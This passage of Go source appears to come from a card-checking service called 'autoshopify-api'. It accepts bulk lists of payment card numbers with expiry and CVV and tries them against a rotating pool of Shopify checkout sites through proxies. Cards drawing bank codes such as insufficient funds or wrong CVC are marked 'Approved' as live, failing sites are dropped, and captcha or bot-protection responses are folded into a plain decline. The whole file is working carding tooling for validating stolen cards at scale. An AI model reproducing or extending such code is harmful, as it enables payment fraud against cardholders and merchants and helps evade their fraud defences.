	if i := strings.Index(p, "://"); i >= 0 {
		scheme := strings.ToLower(p[:i])
		if scheme != "http" && scheme != "socks5" {
			return "", fmt.Errorf("unsupported proxy scheme '%s' - use http:// or socks5:// or ip:port:user:pass", scheme)
		}
		u, err := url.Parse(p)
		if err != nil {
			return "", fmt.Errorf("invalid proxy '%s': %v", raw, err)
		}
		host := u.Hostname()
		port := u.Port()
		if host == "" || !apiPortValid(port) {
			return "", fmt.Errorf("invalid proxy '%s' - expected ip:port:user:pass", raw)
		}
		if u.User != nil {
			user := u.User.Username()
			if user == "" {
				return "", fmt.Errorf("proxy missing username - '%s'", raw)
			}
			pass, has := u.User.Password()
			if !has {
				return fmt.Sprintf("%s://%s@%s:%s", scheme, user, host, port), nil
			}
			return fmt.Sprintf("%s://%s:%s@%s:%s", scheme, user, apiEncodeProxyPass(pass), host, port), nil
		}
		return fmt.Sprintf("%s://%s:%s", scheme, host, port), nil
	}
	parts := strings.SplitN(p, ":", 4)
	switch len(parts) {
	case 4:
		host, port, user, pw := parts[0], parts[1], parts[2], parts[3]
		if host == "" || !apiPortValid(port) || user == "" {
			return "", fmt.Errorf("invalid proxy format - expected ip:port:user:pass, got '%s'", raw)
		}
		return fmt.Sprintf("http://%s:%s@%s:%s", user, apiEncodeProxyPass(pw), host, port), nil
	case 2:
		host, port := parts[0], parts[1]
		if host == "" || !apiPortValid(port) {
			return "", fmt.Errorf("invalid proxy format - expected ip:port or ip:port:user:pass, got '%s'", raw)
		}
		// socks heuristic kept
		u := &url.URL{Scheme: proxySchemeForPort(host + ":" + port), Host: host + ":" + port}
		return u.String(), nil
	default:
		return "", fmt.Errorf("invalid proxy format - expected ip:port:user:pass, got '%s'", raw)
	}
}

func apiProxyDisplay(proxy string) string {
	u, err := url.Parse(proxy)
	if err != nil || u.User == nil {
		return proxy
	}
	user := u.User.Username()
	return fmt.Sprintf("%s://%s:***@%s", u.Scheme, user, u.Host)
}

// ---------------------------------------------------------------------------
// outcome classification (go-updated tables, subset)
// ---------------------------------------------------------------------------

var codeEvictExact = map[string]bool{
	"VALIDATION_CUSTOM":        true,
	"UNSUPPORTED_GATEWAY":      true,
	"VARIANT_UNAVAILABLE":      true,
	"MERCHANDISE_OUT_OF_STOCK": true,
}

var codeEvictSubstrings = []string{"merchan", "product"}

var codeBotDetect = map[string]bool{
	"CAPTCHA_REQUIRED":    true,
	"CHECKPOINT_REQUIRED": true,
	"BOT_PROTECTION":      true,
}

var codeApprovedMap = map[string]bool{
	"INSUFFICIENT_FUNDS": true,
	"INCORRECT_CVC":      true,
	"INVALID_CVC":        true,
	"INCORRECT_PIN":      true,
	"INVALID_NUMBER":     true,

	"DELIVERY_INVALID_POSTAL_CODE_FOR_COUNTRY": true,
	"PAYMENTS_INVALID_POSTAL_CODE_FOR_COUNTRY": true,
	"DELIVERY_INVALID_POSTAL_CODE_FOR_ZONE":    true,
	"PAYMENTS_INVALID_POSTAL_CODE_FOR_ZONE":    true,

	"DELIVERY_PHONE_NUMBER_DOES_NOT_MATCH_EXPECTED_PATTERN": true,
	"PAYMENTS_PHONE_NUMBER_DOES_NOT_MATCH_EXPECTED_PATTERN": true,
}

// codeFromMessage digs a machine-readable code token out of free text.
func codeFromMessage(msg string) string {
	clean := strings.TrimSpace(extractCleanResponse(msg))
	if clean == "" || clean == "UNKNOWN_ERROR" {
		return ""
	}
	up := strings.ToUpper(clean)
	if !strings.Contains(up, "_") || len(up) > 80 {
		return ""
	}
	return up
}

func isCodeEvictable(code string) bool {
	if code == "" {
		return false
	}
	n := strings.ToUpper(strings.TrimSpace(code))
	if codeEvictExact[n] {
		return true
	}
	low := strings.ToLower(n)
	for _, sub := range codeEvictSubstrings {
		if strings.Contains(low, sub) {
			return true
		}
	}
	return false
}

// classifyLite derives Charged/Approved booleans the way buildResult did.
func classifyLite(msg string) (charged, approved bool) {
	code := codeFromMessage(msg)
	if msg == "ORDER_PLACED" || code == "ORDER_PLACED" {
		charged = true
	}
	if codeApprovedMap[code] {
		approved = true
	}
	// bank was reached with a specific (live-card) verdict
	if msg == "OTP_REQUIRED" || msg == "NO_FUNDS" || msg == "INSUFFICIENT_FUNDS" {
		approved = true
	}
	return charged, approved
}

// displayResponseFor collapses bot-detect codes to a generic decline.
func displayResponseFor(msg string) string {
	code := codeFromMessage(msg)
	if codeBotDetect[code] || strings.Contains(strings.ToLower(msg), "captcha") {
		return "CARD_DECLINED"
	}
	if len(msg) > 60 {
		return msg[:60]
	}
	return msg
}

// ---------------------------------------------------------------------------
// result builder (go-updated buildResult shape)
// ---------------------------------------------------------------------------

func apiBuildResult(ccRaw string, ok bool, msg, gw, tp, curr, site, proxy string, elapsed time.Duration) map[string]string {
	priceStr := tp
	if priceStr == "" || priceStr == "0.00" {
		priceStr = "?"
	}
	currStr := curr
	if currStr == "" {
		currStr = "USD"
	}
	gateStr := gw
	if gateStr == "" || gateStr == "UNKNOWN" {
		gateStr = "" // no gateway discovered before failure
	}
	charged, approved := classifyLite(msg)
	isCharged, isApproved := "False", "False"
	if charged {
		isCharged = "True"
	}
	if approved {
		isApproved = "True"
	}
	response := displayResponseFor(msg)
	if !ok && charged {
		// defensive: charged without ok still counts
		ok = true
	}
	message := msg
	if charged {
		message = "Payment Successful"
	}
	var proxyD string
	if gw == "" && !ok {
		proxyD = apiProxyDisplay(proxy)
	} else {
		proxyD = apiProxyDisplay(proxy)
	}
	return map[string]string{
		"Response": response,
		"Message":  message,
		"Code":     codeFromMessage(msg),
		"Site":     site,
		"Proxy":    proxyD,
		"CC":       ccRaw,
		"Price":    priceStr + " " + currStr,
		"Gate":     gateStr,
		"Charged":  isCharged,
		"Approved": isApproved,
		"Status":   map[bool]string{true: "success", false: "failed"}[ok],
		"Time":     fmt.Sprintf("%.1fs", elapsed.Seconds()),
	}
}

// ---------------------------------------------------------------------------
// debug ring
// ---------------------------------------------------------------------------

type dbgEntry struct {
	ID       string `json:"id"`
	TS       string `json:"ts"`
	CC6      string `json:"cc6"`
	Site     string `json:"site"`
	Proxy    string `json:"proxy"`
	OK       bool   `json:"ok"`
	Message  string `json:"message"`
	Gateway  string `json:"gateway"`
	Price    string `json:"price"`
	Currency string `json:"currency"`
	Charged  bool   `json:"charged"`
	Approved bool   `json:"approved"`
	RawCode  string `json:"code"`
}

var dbgMu sync.Mutex
var dbgRing []dbgEntry
var dbgSeq uint64

const dbgRingCap = 200

func dbgAdd(e *dbgEntry) {
	dbgMu.Lock()
	defer dbgMu.Unlock()
	dbgSeq++
	e.ID = strconv.FormatUint(dbgSeq, 10)
	e.TS = time.Now().UTC().Format(time.RFC3339)
	dbgRing = append(dbgRing, *e)
	if len(dbgRing) > dbgRingCap {
		dbgRing = dbgRing[len(dbgRing)-dbgRingCap:]
	}
}

func handleDebug(w http.ResponseWriter, r *http.Request) {
	dbgMu.Lock()
	defer dbgMu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	p := r.URL.Path
	rest := ""
	if p == "/debug" {
		rest = ""
	} else {
		rest = strings.TrimPrefix(p, "/debug/")
	}
	if rest == "" {
		start := 0
		if len(dbgRing) > 50 {
			start = len(dbgRing) - 50
		}
		items := dbgRing[start:]
		if items == nil {
			items = []dbgEntry{}
		}
		json.NewEncoder(w).Encode(map[string]interface{}{"count": len(dbgRing), "items": items})
		return
	}
	for i := len(dbgRing) - 1; i >= 0; i-- {
		if dbgRing[i].ID == rest {
			json.NewEncoder(w).Encode(dbgRing[i])
			return
		}
	}
	w.WriteHeader(http.StatusNotFound)
	w.Write([]byte(`{"error":"debug id not found"}`))
}

// ---------------------------------------------------------------------------
// health + stats (go-updated payloads)
// ---------------------------------------------------------------------------

func handleHealth(w http.ResponseWriter, r *http.Request) {
	jsonResp(w, 200, map[string]interface{}{
		"status":       "ok",
		"service":      "autoshopify-api",
		"sites":        len(sitePool),
		"workers_cap":  cap(checkSem),
		"workers_busy": int(atomic.LoadInt64(&activeWorkers)),
	})
}

func handleStats(w http.ResponseWriter, r *http.Request) {
	uptimeSec := int64(time.Since(apiStartTime).Seconds())
	cores := runtime.NumCPU()

	var load1, load5, load15 float64
	if raw, err := os.ReadFile("/proc/loadavg"); err == nil {
		fmt.Sscanf(string(raw), "%f %f %f", &load1, &load5, &load15)
	}
	cpuPct := 0.0
	if cores > 0 {
		cpuPct = load1 / float64(cores) * 100
		if cpuPct > 100 {
			cpuPct = 100
		}
	}

	var ramTotalKB, ramFreeKB, ramAvailKB int64
	if raw, err := os.ReadFile("/proc/meminfo"); err == nil {
		for _, line := range strings.SplitN(string(raw), "\n", 30) {
			var key string
			var val int64
			fmt.Sscanf(line, "%s %d", &key, &val)
			switch key {
			case "MemTotal:":
				ramTotalKB = val
			case "MemFree:":
				ramFreeKB = val
			case "MemAvailable:":
				ramAvailKB = val
			}
		}
	}
	ramUsedKB := ramTotalKB - ramAvailKB
	if ramAvailKB == 0 {
		ramUsedKB = ramTotalKB - ramFreeKB
	}
	ramPct := 0.0
	if ramTotalKB > 0 {
		ramPct = math.Round(float64(ramUsedKB)/float64(ramTotalKB)*1000) / 10
	}

	var diskUsedGB, diskTotalGB float64
	var st syscall.Statfs_t
	if err := syscall.Statfs("/", &st); err == nil {
		total := float64(st.Blocks) * float64(st.Bsize)
		free := float64(st.Bavail) * float64(st.Bsize)
		diskTotalGB = math.Round(total/1e9*100) / 100
		diskUsedGB = math.Round((total-free)/1e9*100) / 100
	}

	jsonResp(w, 200, map[string]interface{}{
		"cpu_pct":       math.Round(cpuPct*10) / 10,
		"cpu_cores":     cores,
		"ram_used_gb":   math.Round(float64(ramUsedKB)/1e6*100) / 100,
		"ram_total_gb":  math.Round(float64(ramTotalKB)/1e6*100) / 100,
		"ram_pct":       ramPct,
		"disk_used_gb":  diskUsedGB,
		"disk_total_gb": diskTotalGB,
		"load_1m":       math.Round(load1*100) / 100,
		"load_5m":       math.Round(load5*100) / 100,
		"load_15m":      math.Round(load15*100) / 100,
		"uptime_sec":    uptimeSec,
		"active_checks": int(atomic.LoadInt64(&activeWorkers)),
		"workers_cap":   cap(checkSem),
		"sites":         len(sitePool),
		"goroutines":    runtime.NumGoroutine(),
	})
}

// ---------------------------------------------------------------------------
// batch: card list in body, NDJSON of buildResult maps (go-updated semantics)
// ---------------------------------------------------------------------------

func handleBatchNew(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonResp(w, 405, map[string]string{"error": "POST only"})
		return
	}

	q := r.URL.Query()
	proxyNorm, err := apiNormalizeProxy(strings.TrimSpace(q.Get("proxy")))
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": err.Error()})
		return
	}
	maxPrice := 0.0
	if under := strings.TrimSpace(q.Get("under")); under != "" {
		f, ferr := strconv.ParseFloat(under, 64)
		if ferr != nil {
			jsonResp(w, 400, map[string]string{"error": "Invalid under= value"})
			return
		}
		maxPrice = f
	}
	pinnedSite := ""
	if raw := strings.TrimSpace(q.Get("site")); raw != "" {
		pinnedSite = siteNormalizeURL(raw)
	}
	// cvv override for all cards (optional)
	cvvOverride := strings.TrimSpace(q.Get("cvv"))
	r.Body = http.MaxBytesReader(w, r.Body, 8<<20)
	body, err := io.ReadAll(r.Body)
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": "body read: " + err.Error()})
		return
	}
	var ccs []string
	for _, l := range strings.Split(string(body), "\n") {
		l = strings.TrimSpace(l)
		if l != "" && !strings.HasPrefix(l, "#") {
			ccs = append(ccs, l)
		}
	}
	if len(ccs) == 0 {
		jsonResp(w, 400, map[string]string{"error": "No valid CCs in body"})
		return
	}

	siteSemAcquire := func(ctx context.Context) bool {
		select {
		case checkSem <- struct{}{}:
			return true
		case <-ctx.Done():
			return false
		case <-time.After(5 * time.Second):
			return true // proceed anyway: per-goroutine work is small
		}
	}

	w.Header().Set("Content-Type", "application/x-ndjson")
	w.Header().Set("X-Accel-Buffering", "no")
	w.WriteHeader(200)
	flusher, canFlush := w.(http.Flusher)

	concurrency := workerCap()
	if concurrency > len(ccs) {
		concurrency = len(ccs)
	}
	sem := make(chan struct{}, concurrency)
	results := make(chan []byte, 64)
	var wg sync.WaitGroup
	for _, ccRaw := range ccs {
		wg.Add(1)
		go func(ccLine string) {
			defer wg.Done()
			select {
			case sem <- struct{}{}:
				defer func() { <-sem }()
			case <-r.Context().Done():
				return
			}
			t0 := time.Now()
			cc, mes, ano, cvv, err := normalizeCheckInput(&CheckRequest{CC: ccLine, Mes: "", Ano: "", CVV: ""})
			if err != nil {
				// accept pipe lines too
				fields := strings.Split(ccLine, "|")
				if len(fields) == 4 {
					cc, mes, ano, cvv, err = normalizeCheckInput(&CheckRequest{CC: strings.TrimSpace(fields[0]), Mes: strings.TrimSpace(fields[1]), Ano: strings.TrimSpace(fields[2]), CVV: strings.TrimSpace(fields[3])})
				}
				if cvvOverride != "" && err == nil {
					cc, mes, ano, cvv, err = normalizeCheckInput(&CheckRequest{CC: strings.TrimSpace(fields[0]), Mes: strings.TrimSpace(fields[1]), Ano: strings.TrimSpace(fields[2]), CVV: cvvOverride})
				}
			}
			if err != nil {
				b, _ := json.Marshal(map[string]string{"CC": ccLine, "error": err.Error()})
				results <- b
				return
			}
			atomic.AddInt64(&activeWorkers, 1)
			tried := map[string]bool{}
			var ok bool
			var msg, gw, tp, curr string
			used := pinnedSite
			for attempt := 0; attempt < 3; attempt++ {
				site := used
				if attempt > 0 && pinnedSite == "" {
					site = ""
				}
				if pinnedSite != "" {
					site = pinnedSite
				} else {
					site = poolNext(tried)
				}
				if site == "" {
					break
				}
				used = site
				tried[site] = true
				ctx, cancel := context.WithTimeout(r.Context(), 180*time.Second)
				if !siteSemAcquire(ctx) {
					cancel()
					break
				}
				atomic.AddInt64(&activeWorkers, 1)
				ok, msg, gw, tp, curr = checkWithRetries(ctx, cc, mes, ano, cvv, site, "", proxyNorm, false, maxPrice)
				atomic.AddInt64(&activeWorkers, -1)
				cancel()
				<-checkSem
				if ok || !retriableFailure(msg) {
					break
				}
				if isCodeEvictable(codeFromMessage(msg)) {
					poolDeny(site)
				}
			}
			atomic.AddInt64(&activeWorkers, -1)
			if msg == "" {
				msg = "NO SITES"
			}
			if pinnedSite == "" && isCodeEvictable(codeFromMessage(msg)) {
				poolDeny(used)
			}
			elapsed := time.Since(t0)
			dbge := dbgEntry{
				CC6:      safePrefix(cc, 6),
				Site:     used,
				Proxy:    apiProxyDisplay(proxyNorm),
				OK:       ok,
				Message:  msg,
				Gateway:  gw,
				Price:    tp,
				Currency: curr,
			}
			if c, a := classifyLite(msg); true {
				dbge.Charged, dbge.Approved = c, a
			}
			dbge.RawCode = codeFromMessage(msg)
			dbgAdd(&dbge)

			out := apiBuildResult(ccLine, ok, msg, gw, tp, curr, used, proxyNorm, elapsed)
			b, _ := json.Marshal(out)
			select {
			case results <- b:
			case <-r.Context().Done():
				return
			}

			fmt.Printf("[batch] site=%s ok=%v verdict=%s took=%s\n", used, ok, msg, time.Since(t0).Round(time.Millisecond))
		}(ccRaw)
	}
	go func() {
		wg.Wait()
		close(results)
	}()
	for line := range results {
		w.Write(line)
		w.Write([]byte("\n"))
		if canFlush {
			flusher.Flush()
		}
	}
}

func safePrefix(s string, n int) string {
	if len(s) > n {
		return s[:n]
	}
	return s
}

// ---------------------------------------------------------------------------
// handleCheck — go-updated surface (replaces the legacy single-check shape)
// ---------------------------------------------------------------------------

func handleCheck(w http.ResponseWriter, r *http.Request) {
	atomic.AddInt64(&activeWorkers, 1)
	defer atomic.AddInt64(&activeWorkers, -1)

	params, err := apiParseParams(r)
	if err != nil {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusBadRequest)
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	proxyNorm, err := apiNormalizeProxy(params.Proxy)
	if err != nil {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusBadRequest)
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	cc, mes, ano, cvv, verr := apiCardFields(params)
	if verr != nil {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusBadRequest)
		json.NewEncoder(w).Encode(map[string]string{"error": verr.Error()})
		return
	}

	site := siteNormalizeURL(params.Site)
	pinned := site != ""
	tried := map[string]bool{}
	if !pinned {
		if site = poolNext(tried); site == "" {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusServiceUnavailable)
			json.NewEncoder(w).Encode(map[string]string{"error": "No sites loaded"})
			return
		}
	}

	ctx, cancel := context.WithTimeout(r.Context(), 180*time.Second)
	defer cancel()

	select {
	case checkSem <- struct{}{}:
		defer func() { <-checkSem }()
	case <-time.After(gateWait):
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusServiceUnavailable)
		json.NewEncoder(w).Encode(map[string]string{"error": "at capacity", "statusCode": "RATE_LIMITED"})
		return
	case <-r.Context().Done():
		return
	}

	start := time.Now()
	ok, msg, gw, tp, curr := checkWithRetries(ctx, cc, mes, ano, cvv, site, params.VariantID, proxyNorm, false, params.MaxPrice)
	elapsed := time.Since(start)

	if !pinned && isCodeEvictable(codeFromMessage(msg)) {
		poolDeny(site)
	}

	charged, approved := classifyLite(msg)
	dbge := dbgEntry{
		CC6:      safePrefix(cc, 6),
		Site:     site,
		Proxy:    apiProxyDisplay(proxyNorm),
		OK:       ok,
		Message:  msg,
		Gateway:  gw,
		Price:    tp,
		Currency: curr,
		Charged:  charged,
		Approved: approved,
		RawCode:  codeFromMessage(msg),
	}
	dbgAdd(&dbge)

	out := apiBuildResult(params.CCRaw, ok, msg, gw, tp, curr, site, proxyNorm, elapsed)
	fmt.Printf("[check] site=%s ok=%v verdict=%s took=%s\n", site, ok, msg, time.Since(start).Round(time.Millisecond))
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(out)
}

// bulk worker price hook: /bulk stays legacy; maxPrice unset (0)

// jsonResp writes a status-coded JSON body.
func jsonResp(w http.ResponseWriter, code int, v interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	json.NewEncoder(w).Encode(v)
}
